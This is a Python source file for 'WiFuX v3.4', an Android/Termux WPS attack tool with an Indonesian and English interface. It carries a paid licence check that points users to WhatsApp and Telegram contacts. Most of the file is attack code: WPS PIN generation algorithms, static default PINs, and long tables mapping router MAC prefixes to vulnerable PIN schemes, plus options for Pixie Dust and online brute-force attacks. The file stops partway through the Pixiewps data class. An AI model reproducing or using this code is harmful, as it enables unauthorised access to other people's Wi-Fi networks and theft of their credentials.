import sys
import subprocess
import os
import tempfile
import shutil
import re
import codecs
import socket
import pathlib
import time
from datetime import datetime
import collections
import statistics
import csv
import json
from typing import Dict
# ── Bahasa / Language (id|en) ─────────────────
def _load_lang():
    env = os.environ.get('WIFUX_LANG', '').strip().lower()
    if env in ('id', 'en'):
        return env
    try:
        val = (pathlib.Path.home() / '.WiFuX' / 'lang').read_text(encoding='utf-8').strip().lower()
        if val in ('id', 'en'):
            return val
    except Exception:
        pass
    # Deteksi bahasa sistem perangkat (Android locale)
    try:
        import subprocess as _sp
        for _prop in ('persist.sys.locale', 'ro.product.locale', 'persist.sys.language'):
            _loc = _sp.run(['getprop', _prop], capture_output=True, text=True, timeout=3).stdout.strip().lower()
            if _loc:
                return 'id' if _loc.startswith(('id', 'in')) else 'en'
    except Exception:
        pass
    import locale as _locale
    _loc = (_locale.getdefaultlocale()[0] or '').lower()
    if _loc:
        return 'id' if _loc.startswith(('id', 'in')) else 'en'
    return 'id'

LANG = _load_lang()

def set_lang(lang):
    global LANG
    if lang in ('id', 'en'):
        LANG = lang
        os.environ['WIFUX_LANG'] = lang
        try:
            d = pathlib.Path.home() / '.WiFuX'
            d.mkdir(parents=True, exist_ok=True)
            (d / 'lang').write_text(lang + '\n', encoding='utf-8')
        except Exception:
            pass
    return LANG

def tr(id_text, en_text):
    return id_text if LANG == 'id' else en_text
import re as _re
def _valid_bssid(v):
    if not _re.fullmatch(r'([0-9A-Fa-f]{2}:){5}[0-9A-Fa-f]{2}', v or ''):
        raise __import__('argparse').ArgumentTypeError(tr('Format BSSID tidak valid (AA:BB:CC:DD:EE:FF)', 'Invalid BSSID format (AA:BB:CC:DD:EE:FF)'))
    return v.upper()
def _valid_iface(v):
    if not _re.fullmatch(r'[A-Za-z0-9_.-]{1,16}', v or ''):
        raise __import__('argparse').ArgumentTypeError(tr('Nama interface tidak valid', 'Invalid interface name'))
    return v


def _wifux_dir():
    d = pathlib.Path.home() / '.WiFuX'
    try:
        d.mkdir(parents=True, exist_ok=True)
    except Exception:
        pass
    return d

# ── Lisensi offline per perangkat / Offline per-device license (v3.4) ──
_LICENSE_N = 16517214480402052456674370263535900255504924749837358809032606960990818281875688553083229960173317921911137155235138822404317448089352799649056081094020578226317981886410982110154688415861338778829749905988936340587261206731732252276401323877797658104364337898271640470743090124890471456180672531261441313642573662127148739414600536954837209200573705773046252105399113833168234631307740500815713514668100135263884517460384631572893100935772864240391321876003698335267155473473729978595464234727855630239473688020525502274969711069053071566995927372075585935705864443937123928671947097587972383932892110122904795756327
_LICENSE_E = 65537
def _device_id():
    raw = ''
    try:
        out = subprocess.run(['settings', 'get', 'secure', 'android_id'], capture_output=True, text=True, timeout=5).stdout.strip()
        if out and out.lower() not in ('null', 'unknown'):
            raw = 'android:' + out
    except Exception:
        pass
    if not raw:
        try:
            raw = 'machine:' + pathlib.Path('/etc/machine-id').read_text(encoding='utf-8').strip()
        except Exception:
            raw = ''
    if not raw or raw.endswith(':'):
        import uuid as _uuid
        raw = 'host:' + socket.gethostname() + ':' + format(_uuid.getnode(), '012x')
    import hashlib as _hashlib, base64 as _base64
    digest = _hashlib.sha256(('WiFuX|' + raw).encode()).digest()
    code = _base64.b32encode(digest[:9]).decode().rstrip('=')
    return 'WFX-' + '-'.join(code[i:i+4] for i in range(0, 12, 4))
def _license_valid(key, device_id):
    try:
        import base64 as _base64, hashlib as _hashlib
        clean = ''.join((key or '').split()).replace('-', '').upper()
        sig = _base64.b32decode(clean + '=' * ((8 - len(clean) % 8) % 8))
        if len(sig) != 256:
            return False
        m = pow(int.from_bytes(sig, 'big'), _LICENSE_E, _LICENSE_N).to_bytes(256, 'big')
        digest_info = bytes.fromhex('3031300d060960864801650304020105000420') + _hashlib.sha256(('WiFuX-LICENSE|' + device_id).encode()).digest()
        return m[:2] == b'\x00\x01' and m.endswith(digest_info) and set(m[2:-len(digest_info)-1]) == {255} and m[-len(digest_info)-1] == 0
    except Exception:
        return False
def _license_info(key, device_id):
    """Kembalikan dict {owner, expiry} bila kunci valid & belum kedaluwarsa, else None.
    Format lama: tanda tangan device saja (selamanya). Format v2: SIG.PAYLOAD
    PAYLOAD base32 dari 'device|expiryYYYY-MM-DD/FOREVER|owner'."""
    try:
        import base64 as _b64, hashlib as _h, datetime as _dt
        key = (key or '').strip()
        if '.' in key:
            sig_part, payload_part = key.rsplit('.', 1)
            clean = ''.join(payload_part.split()).replace('-', '').upper()
            payload = _b64.b32decode(clean + '=' * ((8 - len(clean) % 8) % 8)).decode('utf-8')
            dev, expiry, owner = (payload.split('|', 2) + ['', ''])[:3]
            if dev != device_id:
                return None
            if expiry != 'FOREVER':
                if _dt.date.today() > _dt.date.fromisoformat(expiry):
                    return None
            msg = 'WiFuX-LICENSE2|' + payload
            info = {'owner': owner, 'expiry': expiry}
        else:
            sig_part = key
            msg = 'WiFuX-LICENSE|' + device_id
            info = {'owner': '', 'expiry': 'FOREVER'}
        clean = ''.join(sig_part.split()).replace('-', '').upper()
        sig = _b64.b32decode(clean + '=' * ((8 - len(clean) % 8) % 8))
        if len(sig) != 256:
            return None
        m = pow(int.from_bytes(sig, 'big'), _LICENSE_E, _LICENSE_N).to_bytes(256, 'big')
        digest_info = bytes.fromhex('3031300d060960864801650304020105000420') + _h.sha256(msg.encode()).digest()
        if m[:2] == b'\x00\x01' and m.endswith(digest_info) and set(m[2:-len(digest_info)-1]) == {255} and m[-len(digest_info)-1] == 0:
            return info
        return None
    except Exception:
        return None
def _saved_license_info():
    try:
        saved = (_wifux_dir() / 'license').read_text(encoding='utf-8').strip()
    except Exception:
        return None
    return _license_info(saved, _device_id()) if saved else None
def _require_license():
    device_id = _device_id()
    lic_path = _wifux_dir() / 'license'
    try:
        saved = lic_path.read_text(encoding='utf-8').strip()
    except Exception:
        saved = ''
    if saved and _license_info(saved, device_id):
        return True
    import subprocess as _sp, urllib.parse as _up
    red, green, yellow, cyan, white, reset = '\x1b[1;31m', '\x1b[1;32m', '\x1b[1;33m', '\x1b[1;36m', '\x1b[1;97m', '\x1b[0m'
    def _open_contact(url):
        cmds = []
        try:
            if os.getuid() == 0:
                cmds.append(['su', '-c', f'am start --user 0 -a android.intent.action.VIEW -d "{url}"'])
        except Exception:
            pass
        cmds += [['termux-open-url', url], ['xdg-open', url]]
        for cmd in cmds:
            try:
                if _sp.run(cmd, stdout=_sp.DEVNULL, stderr=_sp.DEVNULL, timeout=10).returncode == 0:
                    return
            except Exception:
                continue
        print(url)
    while True:
        print(f'{yellow}🔐 ' + tr('WiFuX Premium memerlukan kunci izin dari GsmXteaM.', 'WiFuX Premium requires a permission key from GsmXteaM.') + reset)
        print(f'{cyan}' + tr('ID perangkat Anda:', 'Your device ID:') + f'{reset} {green}{device_id}{reset}')
        print(f'{white}' + tr('Minta kunci izin dengan mengirim ID perangkat ke:', 'Request a permission key by sending your device ID to:') + reset)
        print(f'  {green}[1]{reset} {green}WhatsApp{reset}')
        print(f'  {cyan}[2]{reset} {cyan}Telegram{reset}')
        print(f'  {yellow}[3]{reset} {yellow}' + tr('Masukkan kunci izin', 'Enter permission key') + reset)
        print(f'  {red}[0]{reset} {red}' + tr('Keluar', 'Exit') + reset)
        try:
            choice = input(f'{cyan}' + tr('Pilih menu: ', 'Select option: ') + reset).strip()
        except (KeyboardInterrupt, EOFError):
            print()
            return False
        if choice == '1':
            _open_contact('https://wa.me/6285926412675?text=' + _up.quote(tr('Halo GsmXteaM, saya minta kunci izin WiFuX. ID perangkat: ', 'Hello GsmXteaM, I request a WiFuX permission key. Device ID: ') + device_id))
            continue
        if choice == '2':
            _open_contact('https://t.me/crv9x')
            continue
        if choice in ('0', 'q', ''):
            return False
        if choice != '3':
            continue
        try:
            key = input(tr('Masukkan kunci izin (kosong untuk keluar): ', 'Enter permission key (empty to exit): ')).strip()
        except (KeyboardInterrupt, EOFError):
            print()
            return False
        if not key:
            return False
        if not _license_info(key, device_id):
            print(tr('Kunci izin tidak valid untuk perangkat ini.', 'Permission key is not valid for this device.'))
            continue
        break
    try:
        lic_path.write_text(key + '\n', encoding='utf-8')
    except Exception:
        pass
    print(tr('Kunci izin diterima. Status: Premium. Selamat menggunakan WiFuX!', 'Permission key accepted. Status: Premium. Enjoy WiFuX!'))
    return True


def record_nack(bssid):
    if not bssid:
        return 0
    bssid = bssid.upper()
    path = _wifux_dir() / 'lockout.json'
    try:
        data = json.loads(path.read_text(encoding='utf-8'))
        if not isinstance(data, dict):
            data = {}
    except Exception:
        data = {}
    entry = data.get(bssid, {}) if isinstance(data.get(bssid), dict) else {}
    count = int(entry.get('count', 0)) + 1
    data[bssid] = {'count': count, 'last': datetime.now().isoformat()}
    try:
        path.write_text(json.dumps(data, indent=2), encoding='utf-8')
    except Exception:
        pass
    if count >= 3:
        print('[!] ' + tr(f'WSC NACK ke-{count} untuk {bssid} — router kemungkinan lockout. Berhenti, reboot router, lalu coba sekali saja.',
                          f'WSC NACK #{count} for {bssid} — router is likely locked out. Stop, reboot the router, then try once.'))
    return count

def clear_lockout(bssid):
    if not bssid:
        return
    path = _wifux_dir() / 'lockout.json'
    try:
        data = json.loads(path.read_text(encoding='utf-8'))
        if isinstance(data, dict) and data.pop(bssid.upper(), None) is not None:
            path.write_text(json.dumps(data, indent=2), encoding='utf-8')
    except Exception:
        pass

_PHRASES = [
    ('Select target (press Enter to refresh):', 'Pilih target (Enter untuk refresh):'),
    ('Select the PIN:', 'Pilih PIN:'),
    ('Use previously calculated PIN', 'Pakai PIN hasil hitungan sebelumnya'),
    ('Restore previous session for', 'Pulihkan sesi sebelumnya untuk'),
    ('Exit the script (otherwise continue to AP scan)?', 'Keluar dari script (atau lanjut scan AP)?'),
    ('BSSID not specified (--bssid) — scanning for available networks', 'BSSID tidak ditentukan (--bssid) — memindai jaringan yang tersedia'),
    ('Aborting…', 'Dibatalkan…'),
    ('No WPS networks found!', 'Tidak ada jaringan WPS ditemukan!'),
    ('Turn on your hotspot if turned off!', 'Nyalakan hotspot jika mati!'),
    ('Turn on wifi for some moment then turn off!', 'Nyalakan WiFi sebentar lalu matikan!'),
    ('Turn off location if turned on!', 'Matikan lokasi jika menyala!'),
    ('Restarting in', 'Memulai ulang dalam'), ('second!', 'detik!'),
    ('Invalid number', 'Nomor tidak valid'), ('Run it as root', 'Jalankan sebagai root'),
    ('Unable to up interface', 'Tidak bisa mengaktifkan interface'),
    ('Running wpa_supplicant…', 'Menjalankan wpa_supplicant…'),
    ('Running Pixiewps…', 'Menjalankan Pixiewps…'),
    ('Scanning…', 'Memindai…'), ('Authenticating…', 'Autentikasi…'), ('Authenticated', 'Terautentikasi'),
    ('Associating with AP…', 'Menghubungkan ke AP…'), ('Associated with', 'Terhubung ke'),
    ('Sending EAPOL Start…', 'Mengirim EAPOL Start…'),
    ('Received Identity Request', 'Menerima Identity Request'),
    ('Sending Identity Response…', 'Mengirim Identity Response…'),
    ('Selected AP:', 'AP terpilih:'),
    ('Sending WPS Message', 'Mengirim Pesan WPS'), ('Received WPS Message', 'Menerima Pesan WPS'),
    ('Received WSC NACK', 'Menerima WSC NACK'), ('Error: wrong PIN code', 'Error: kode PIN salah'),
    ('The first half of the PIN is valid', 'Separuh pertama PIN valid'),
    ('Credentials saved to', 'Kredensial disimpan ke'),
    ('Required arguments:', 'Argumen wajib:'), ('Optional arguments:', 'Argumen opsional:'),
    ('Advanced arguments:', 'Argumen lanjutan:'),
    ('Name of the interface to use', 'Nama interface yang dipakai'),
    ('BSSID of the target AP', 'BSSID AP target'),
    ('Use the specified pin (arbitrary string or 4/8 digit pin)', 'Pakai PIN tertentu (string bebas atau PIN 4/8 digit)'),
    ('Run Pixie Dust attack', 'Jalankan serangan Pixie Dust'),
    ('Run online bruteforce attack', 'Jalankan serangan bruteforce online'),
    ('Set the delay between pin attempts', 'Atur jeda antar percobaan PIN'),
    ('Write AP credentials to the file on success', 'Tulis kredensial AP ke file saat berhasil'),
    ('Run Pixiewps with --force option (bruteforce full range)', 'Jalankan Pixiewps dengan --force (bruteforce rentang penuh)'),
    ('Always print Pixiewps command', 'Selalu tampilkan perintah Pixiewps'),
    ('Use custom file with vulnerable devices list', 'Pakai file daftar perangkat rentan sendiri'),
    ('Down network interface when the work is finished', 'Matikan interface jaringan setelah selesai'),
    ('Run in a loop', 'Jalankan berulang (loop)'),
    ('Reverse order of networks in the list of networks. Useful on small displays', 'Balik urutan jaringan di daftar. Berguna di layar kecil'),
    ('Verbose output', 'Output detail (verbose)'), ('Example:', 'Contoh:'),
]
def _localize(text):
    if LANG != 'id' or not isinstance(text, str):
        return text
    for en, idn in _PHRASES:
        if en in text:
            text = text.replace(en, idn)
    return text

import builtins as _builtins
_orig_print = _builtins.print
_orig_input = _builtins.input
def print(*args, **kwargs):
    _orig_print(*[_localize(a) if isinstance(a, str) else a for a in args], **kwargs)
def input(prompt=''):
    return _orig_input(_localize(prompt))

print('\n\x1b[1;32m\n██╗    ██╗██╗███████╗██╗   ██╗██╗  ██╗\n██║    ██║██║██╔════╝██║   ██║╚██╗██╔╝\n██║ █╗ ██║██║█████╗  ██║   ██║ ╚███╔╝ \n██║███╗██║██║██╔══╝  ██║   ██║ ██╔██╗ \n╚███╔███╔╝██║██║     ╚██████╔╝██╔╝ ██╗\n ╚══╝╚══╝ ╚═╝╚═╝      ╚═════╝ ╚═╝  ╚═╝ \n\x1b[1;37m\n[\x1b[1;32m+\x1b[1;37m] Modified By: GsmXteaM (CrackMe)\n[\x1b[1;32m+\x1b[1;37m] GitHub     : GsmXteaM77\n[\x1b[1;32m+\x1b[1;37m] Facebook   : Ojo.Dumeh.Gan\n[\x1b[1;32m+\x1b[1;37m] Website    : https://github.com/GsmXteaM77 \n\x1b[1;32m\n\t\t\tVersion: WiFuX v3.4\n\x1b[1;37m\n')

class NetworkAddress:
    def __init__(self, mac):
        if isinstance(mac, int):
            self._int_repr = mac
            self._str_repr = self._int2mac(mac)
            return
        if isinstance(mac, str):
            self._str_repr = mac.replace('-', ':').replace('.', ':').upper()
            self._int_repr = self._mac2int(mac)
            return
        raise ValueError('MAC address must be string or integer')

    @property
    def string(self):
        return self._str_repr

    @string.setter
    def string(self, value):
        self._str_repr = value
        self._int_repr = self._mac2int(value)

    @property
    def integer(self):
        return self._int_repr

    @integer.setter
    def integer(self, value):
        self._int_repr = value
        self._str_repr = self._int2mac(value)

    def __int__(self):
        return self.integer

    def __str__(self):
        return self.string

    def __iadd__(self, other):
        self.integer += other

    def __isub__(self, other):
        self.integer -= other

    def __eq__(self, other):
        return self.integer == other.integer

    def __ne__(self, other):
        return self.integer != other.integer

    def __lt__(self, other):
        return self.integer < other.integer

    def __gt__(self, other):
        return self.integer > other.integer

    @staticmethod
    def _mac2int(mac):
        return int(mac.replace(':', ''), 16)

    @staticmethod
    def _int2mac(mac):
        mac = hex(mac).split('x')[-1].upper()
        mac = mac.zfill(12)
        mac = ':'.join((mac[i:i + 2] for i in range(0, 12, 2)))
        return mac

    def __repr__(self):
        return 'NetworkAddress(string={}, integer={})'.format(self._str_repr, self._int_repr)


class WPSpin:
    '''WPS pin generator'''

    def __init__(self):
        self.ALGO_MAC = 0
        self.ALGO_EMPTY = 1
        self.ALGO_STATIC = 2
        self.algos = {'pin24': {'name': '24-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin24}, 'pin28': {'name': '28-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin28}, 'pin32': {'name': '32-bit PIN', 'mode': self.ALGO_MAC, 'gen': self.pin32}, 'pinDLink': {'name': 'D-Link PIN', 'mode': self.ALGO_MAC, 'gen': self.pinDLink}, 'pinDLink1': {'name': 'D-Link PIN +1', 'mode': self.ALGO_MAC, 'gen': self.pinDLink1}, 'pinASUS': {'name': 'ASUS PIN', 'mode': self.ALGO_MAC, 'gen': self.pinASUS}, 'pinAirocon': {'name': 'Airocon Realtek', 'mode': self.ALGO_MAC, 'gen': self.pinAirocon}, 'pinEmpty': {'name': 'Empty PIN', 'mode': self.ALGO_EMPTY, 'gen': (lambda mac: '')}, 'pinCisco': {'name': 'Cisco', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 1234567)}, 'pinBrcm1': {'name': 'Broadcom 1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 2017252)}, 'pinBrcm2': {'name': 'Broadcom 2', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 4626484)}, 'pinBrcm3': {'name': 'Broadcom 3', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 7622990)}, 'pinBrcm4': {'name': 'Broadcom 4', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 6232714)}, 'pinBrcm5': {'name': 'Broadcom 5', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 1086411)}, 'pinBrcm6': {'name': 'Broadcom 6', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 3195719)}, 'pinAirc1': {'name': 'Airocon 1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 3043203)}, 'pinAirc2': {'name': 'Airocon 2', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 7141225)}, 'pinDSL2740R': {'name': 'DSL-2740R', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 6817554)}, 'pinRealtek1': {'name': 'Realtek 1', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9566146)}, 'pinRealtek2': {'name': 'Realtek 2', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9571911)}, 'pinRealtek3': {'name': 'Realtek 3', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 4856371)}, 'pinUpvel': {'name': 'Upvel', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 2085483)}, 'pinUR814AC': {'name': 'UR-814AC', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 4397768)}, 'pinUR825AC': {'name': 'UR-825AC', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 529417)}, 'pinOnlime': {'name': 'Onlime', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9995604)}, 'pinEdimax': {'name': 'Edimax', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 3561153)}, 'pinThomson': {'name': 'Thomson', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 6795814)}, 'pinHG532x': {'name': 'HG532x', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 3425928)}, 'pinH108L': {'name': 'H108L', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9422988)}, 'pinONO': {'name': 'CBN ONO', 'mode': self.ALGO_STATIC, 'gen': (lambda mac: 9575521)}}

    @staticmethod
    def checksum(pin):
        '''
        Standard WPS checksum algorithm.
        @pin — A 7 digit pin to calculate the checksum for.
        Returns the checksum value.
        '''

        accum = 0
        while pin:
            accum += 3 * (pin % 10)
            pin = int(pin / 10)
            accum += pin % 10
            pin = int(pin / 10)
        return (10 - accum % 10) % 10

    def generate(self, algo, mac):
        '''
        WPS pin generator
        @algo — the WPS pin algorithm ID
        Returns the WPS pin string value
        '''

        mac = NetworkAddress(mac)
        if algo not in self.algos:
            raise ValueError('Invalid WPS pin algorithm')
        pin = self.algos[algo]['gen'](mac)
        if algo == 'pinEmpty':
            return pin
        pin = pin % 10000000
        pin = str(pin) + str(self.checksum(pin))
        return pin.zfill(8)

    def getAll(self, mac, get_static=True):
        """
        Get all WPS pin's for single MAC
        """

        res = []
        for ID, algo in self.algos.items():
            if not algo['mode'] == self.ALGO_STATIC or get_static:
                item = {}
                item['id'] = ID
                if algo['mode'] == self.ALGO_STATIC:
                    item['name'] = 'Static PIN — ' + algo['name']
                else:
                    item['name'] = algo['name']
                item['pin'] = self.generate(ID, mac)
                res.append(item)
        return res

    def getList(self, mac, get_static=True):
        """
        Get all WPS pin's for single MAC as list
        """

        res = []
        for ID, algo in self.algos.items():
            if not algo['mode'] == self.ALGO_STATIC or get_static:
                res.append(self.generate(ID, mac))
        return res

    def getSuggested(self, mac):
        """
        Get all suggested WPS pin's for single MAC
        """

        algos = self._suggest(mac)
        res = []
        for ID in algos:
            algo = self.algos[ID]
            item = {}
            item['id'] = ID
            if algo['mode'] == self.ALGO_STATIC:
                item['name'] = 'Static PIN — ' + algo['name']
            else:
                item['name'] = algo['name']
            item['pin'] = self.generate(ID, mac)
            res.append(item)
        return res

    def getSuggestedList(self, mac):
        """
        Get all suggested WPS pin's for single MAC as list
        """

        algos = self._suggest(mac)
        res = []
        for algo in algos:
            res.append(self.generate(algo, mac))
        return res

    def getLikely(self, mac):
        res = self.getSuggestedList(mac)
        if res:
            return res[0]

    def _suggest(self, mac):
        '''
        Get algos suggestions for single MAC
        Returns the algo ID
        '''

        mac = mac.replace(':', '').upper()
        algorithms = {'pin24': ('04BF6D', '0E5D4E', '107BEF', '14A9E3', '28285D', '2A285D', '32B2DC', '381766', '404A03', '4E5D4E', '5067F0', '5CF4AB', '6A285D', '8E5D4E', 'AA285D', 'B0B2DC', 'C86C87', 'CC5D4E', 'CE5D4E', 'EA285D', 'E243F6', 'EC43F6', 'EE43F6', 'F2B2DC', 'FCF528', 'FEF528', '4C9EFF', '0014D1', 'D8EB97', '1C7EE5', '84C9B2', 'FC7516', '14D64D', '9094E4', 'BCF685', 'C4A81D', '00664B', '087A4C', '14B968', '2008ED', '346BD3', '4CEDDE', '786A89', '88E3AB', 'D46E5C', 'E8CD2D', 'EC233D', 'ECCB30', 'F49FF3', '20CF30', '90E6BA', 'E0CB4E', 'D4BF7F4', 'F8C091', '001CDF', '002275', '08863B', '00B00C', '081075', 'C83A35', '0022F7', '001F1F', '00265B', '68B6CF', '788DF7', 'BC1401', '202BC1', '308730', '5C4CA9', '62233D', '623CE4', '623DFF', '6253D4', '62559C', '626BD3', '627D5E', '6296BF', '62A8E4', '62B686', '62C06F', '62C61F', '62C714', '62CBA8', '62CDBE', '62E87B', '6416F0', '6A1D67', '6A233D', '6A3DFF', '6A53D4', '6A559C', '6A6BD3', '6A96BF', '6A7D5E', '6AA8E4', '6AC06F', '6AC61F', '6AC714', '6ACBA8', '6ACDBE', '6AD15E', '6AD167', '721D67', '72233D', '723CE4', '723DFF', '7253D4', '72559C', '726BD3', '727D5E', '7296BF', '72A8E4', '72C06F', '72C61F', '72C714', '72CBA8', '72CDBE', '72D15E', '72E87B', '0026CE', '9897D1', 'E04136', 'B246FC', 'E24136', '00E020', '5CA39D', 'D86CE9', 'DC7144', '801F02', 'E47CF9', '000CF6', '00A026', 'A0F3C1', '647002', 'B0487A', 'F81A67', 'F8D111', '34BA9A', 'B4944E'), 'pin28': ('200BC7', '4846FB', 'D46AA8', 'F84ABF'), 'pin32': ('000726', 'D8FEE3', 'FC8B97', '1062EB', '1C5F2B', '48EE0C', '802689', '908D78', 'E8CC18', '2CAB25', '10BF48', '14DAE9', '3085A9', '50465D', '5404A6', 'C86000', 'F46D04', '3085A9', '801F02'), 'pinDLink': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'A0AB1B', 'B8A386', 'C0A0BB', 'CCB255', 'FC7516', '0014D1', 'D8EB97'), 'pinDLink1': ('0018E7', '00195B', '001CF0', '001E58', '002191', '0022B0', '002401', '00265A', '14D64D', '1C7EE5', '340804', '5CD998', '84C9B2', 'B8A386', 'C8BE19', 'C8D3A3', 'CCB255', '0014D1'), 'pinASUS': ('049226', '04D9F5', '08606E', '0862669', '107B44', '10BF48', '10C37B', '14DDA9', '1C872C', '1CB72C', '2C56DC', '2CFDA1', '305A3A', '382C4A', '38D547', '40167E', '50465D', '54A050', '6045CB', '60A44C', '704D7B', '74D02B', '7824AF', '88D7F6', '9C5C8E', 'AC220B', 'AC9E17', 'B06EBF', 'BCEE7B', 'C860007', 'D017C2', 'D850E6', 'E03F49', 'F0795978', 'F832E4', '00072624', '0008A1D3', '00177C', '001EA6', '00304FB', '00E04C0', '048D38', '081077', '081078', '081079', '083E5D', '10FEED3C', '181E78', '1C4419', '2420C7', '247F20', '2CAB25', '3085A98C', '3C1E04', '40F201', '44E9DD', '48EE0C', '5464D9', '54B80A', '587BE906', '60D1AA21', '64517E', '64D954', '6C198F', '6C7220', '6CFDB9', '78D99FD', '7C2664', '803F5DF6', '84A423', '88A6C6', '8C10D4', '8C882B00', '904D4A', '907282', '90F65290', '94FBB2', 'A01B29', 'A0F3C1E', 'A8F7E00', 'ACA213', 'B85510', 'B8EE0E', 'BC3400', 'BC9680', 'C891F9', 'D00ED90', 'D084B0', 'D8FEE3', 'E4BEED', 'E894F6F6', 'EC1A5971', 'EC4C4D', 'F42853', 'F43E61', 'F46BEF', 'F8AB05', 'FC8B97', '7062B8', '78542E', 'C0A0BB8C', 'C412F5', 'C4A81D', 'E8CC18', 'EC2280', 'F8E903F4'), 'pinAirocon': ('0007262F', '000B2B4A', '000EF4E7', '001333B', '00177C', '001AEF', '00E04BB3', '02101801', '0810734', '08107710', '1013EE0', '2CAB25C7', '788C54', '803F5DF6', '94FBB2', 'BC9680', 'F43E61', 'FC8B97'), 'pinEmpty': ('E46F13', 'EC2280', '58D56E', '1062EB', '10BEF5', '1C5F2B', '802689', 'A0AB1B', '74DADA', '9CD643', '68A0F6', '0C96BF', '20F3A3', 'ACE215', 'C8D15E', '000E8F', 'D42122', '3C9872', '788102', '7894B4', 'D460E3', 'E06066', '004A77', '2C957F', '64136C', '74A78E', '88D274', '702E22', '74B57E', '789682', '7C3953', '8C68C8', 'D476EA', '344DEA', '38D82F', '54BE53', '709F2D', '94A7B7', '981333', 'CAA366', 'D0608C'), 'pinCisco': ('001A2B', '00248C', '002618', '344DEB', '7071BC', 'E06995', 'E0CB4E', '7054F5'), 'pinBrcm1': ('ACF1DF', 'BCF685', 'C8D3A3', '988B5D', '001AA9', '14144B', 'EC6264'), 'pinBrcm2': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19'), 'pinBrcm3': ('14D64D', '1C7EE5', '28107B', 'B8A386', 'BCF685', 'C8BE19', '7C034C'), 'pinBrcm4': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'), 'pinBrcm5': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'), 'pinBrcm6': ('14D64D', '1C7EE5', '28107B', '84C9B2', 'B8A386', 'BCF685', 'C8BE19', 'C8D3A3', 'CCB255', 'FC7516', '204E7F', '4C17EB', '18622C', '7C03D8', 'D86CE9'), 'pinAirc1': ('181E78', '40F201', '44E9DD', 'D084B0'), 'pinAirc2': ('84A423', '8C10D4', '88A6C6'), 'pinDSL2740R': ('00265A', '1CBDB9', '340804', '5CD998', '84C9B2', 'FC7516'), 'pinRealtek1': ('0014D1', '000C42', '000EE8'), 'pinRealtek2': ('007263', 'E4BEED'), 'pinRealtek3': ('08C6B3',), 'pinUpvel': ('784476', 'D4BF7F0', 'F8C091'), 'pinUR814AC': ('D4BF7F60',), 'pinUR825AC': ('D4BF7F5',), 'pinOnlime': ('D4BF7F', 'F8C091', '144D67', '784476', '0014D1'), 'pinEdimax': ('801F02', '00E04C'), 'pinThomson': ('002624', '4432C8', '88F7C7', 'CC03FA'), 'pinHG532x': ('00664B', '086361', '087A4C', '0C96BF', '14B968', '2008ED', '2469A5', '346BD3', '786A89', '88E3AB', '9CC172', 'ACE215', 'D07AB5', 'CCA223', 'E8CD2D', 'F80113', 'F83DFF'), 'pinH108L': ('4C09B4', '4CAC0A', '84742A4', '9CD24B', 'B075D5', 'C864C7', 'DC028E', 'FCC897'), 'pinONO': ('5C353B', 'DC537C')}
        res = []
        for algo_id, masks in algorithms.items():
            if mac.startswith(masks):
                res.append(algo_id)
        return res

    def pin24(self, mac):
        return mac.integer & 16777215

    def pin28(self, mac):
        return mac.integer & 268435455

    def pin32(self, mac):
        return mac.integer % 4294967296

    def pinDLink(self, mac):
        nic = mac.integer & 16777215
        pin = nic ^ 5614165
        pin ^= ((pin & 15) << 4) + ((pin & 15) << 8) + ((pin & 15) << 12) + ((pin & 15) << 16) + ((pin & 15) << 20)
        pin %= int(10000000.0)
        if pin < int(1000000.0):
            pin += pin % 9 * int(1000000.0) + int(1000000.0)
        return pin

    def pinDLink1(self, mac):
        mac.integer += 1
        return self.pinDLink(mac)

    def pinASUS(self, mac):
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = ''
        for i in range(7):
            pin += str((b[i % 6] + b[5]) % (10 - (i + b[1] + b[2] + b[3] + b[4] + b[5]) % 7))
        return int(pin)

    def pinAirocon(self, mac):
        b = [int(i, 16) for i in mac.string.split(':')]
        pin = (b[0] + b[1]) % 10 + (b[5] + b[0]) % 10 * 10 + (b[4] + b[5]) % 10 * 100 + (b[3] + b[4]) % 10 * 1000 + (b[2] + b[3]) % 10 * 10000 + (b[1] + b[2]) % 10 * 100000 + (b[0] + b[1]) % 10 * 1000000
        return pin


def recvuntil(pipe, what):
    s = ''
    while True:
        inp = pipe.stdout.read(1)
        if inp == '':
            return s
        s += inp
        if what in s:
            return s

def get_hex(line):
    a = line.split(':', 3)
    return a[2].replace(' ', '').upper()

class PixiewpsData:
    def __init__(self):
        self.pke = ''
        self.pkr = ''
        self.e_hash1 = ''
        self.e_hash2 = ''
        self.authkey = ''
        self.e_nonce = ''

    def clear(self):
        self.__init__()

    def got_all(self):
        return self.pke and self.pkr and self.e_nonce and self.authkey and self.e_hash1 and self.e_hash2

    def get_pixie_cmd(self, full_range=False):
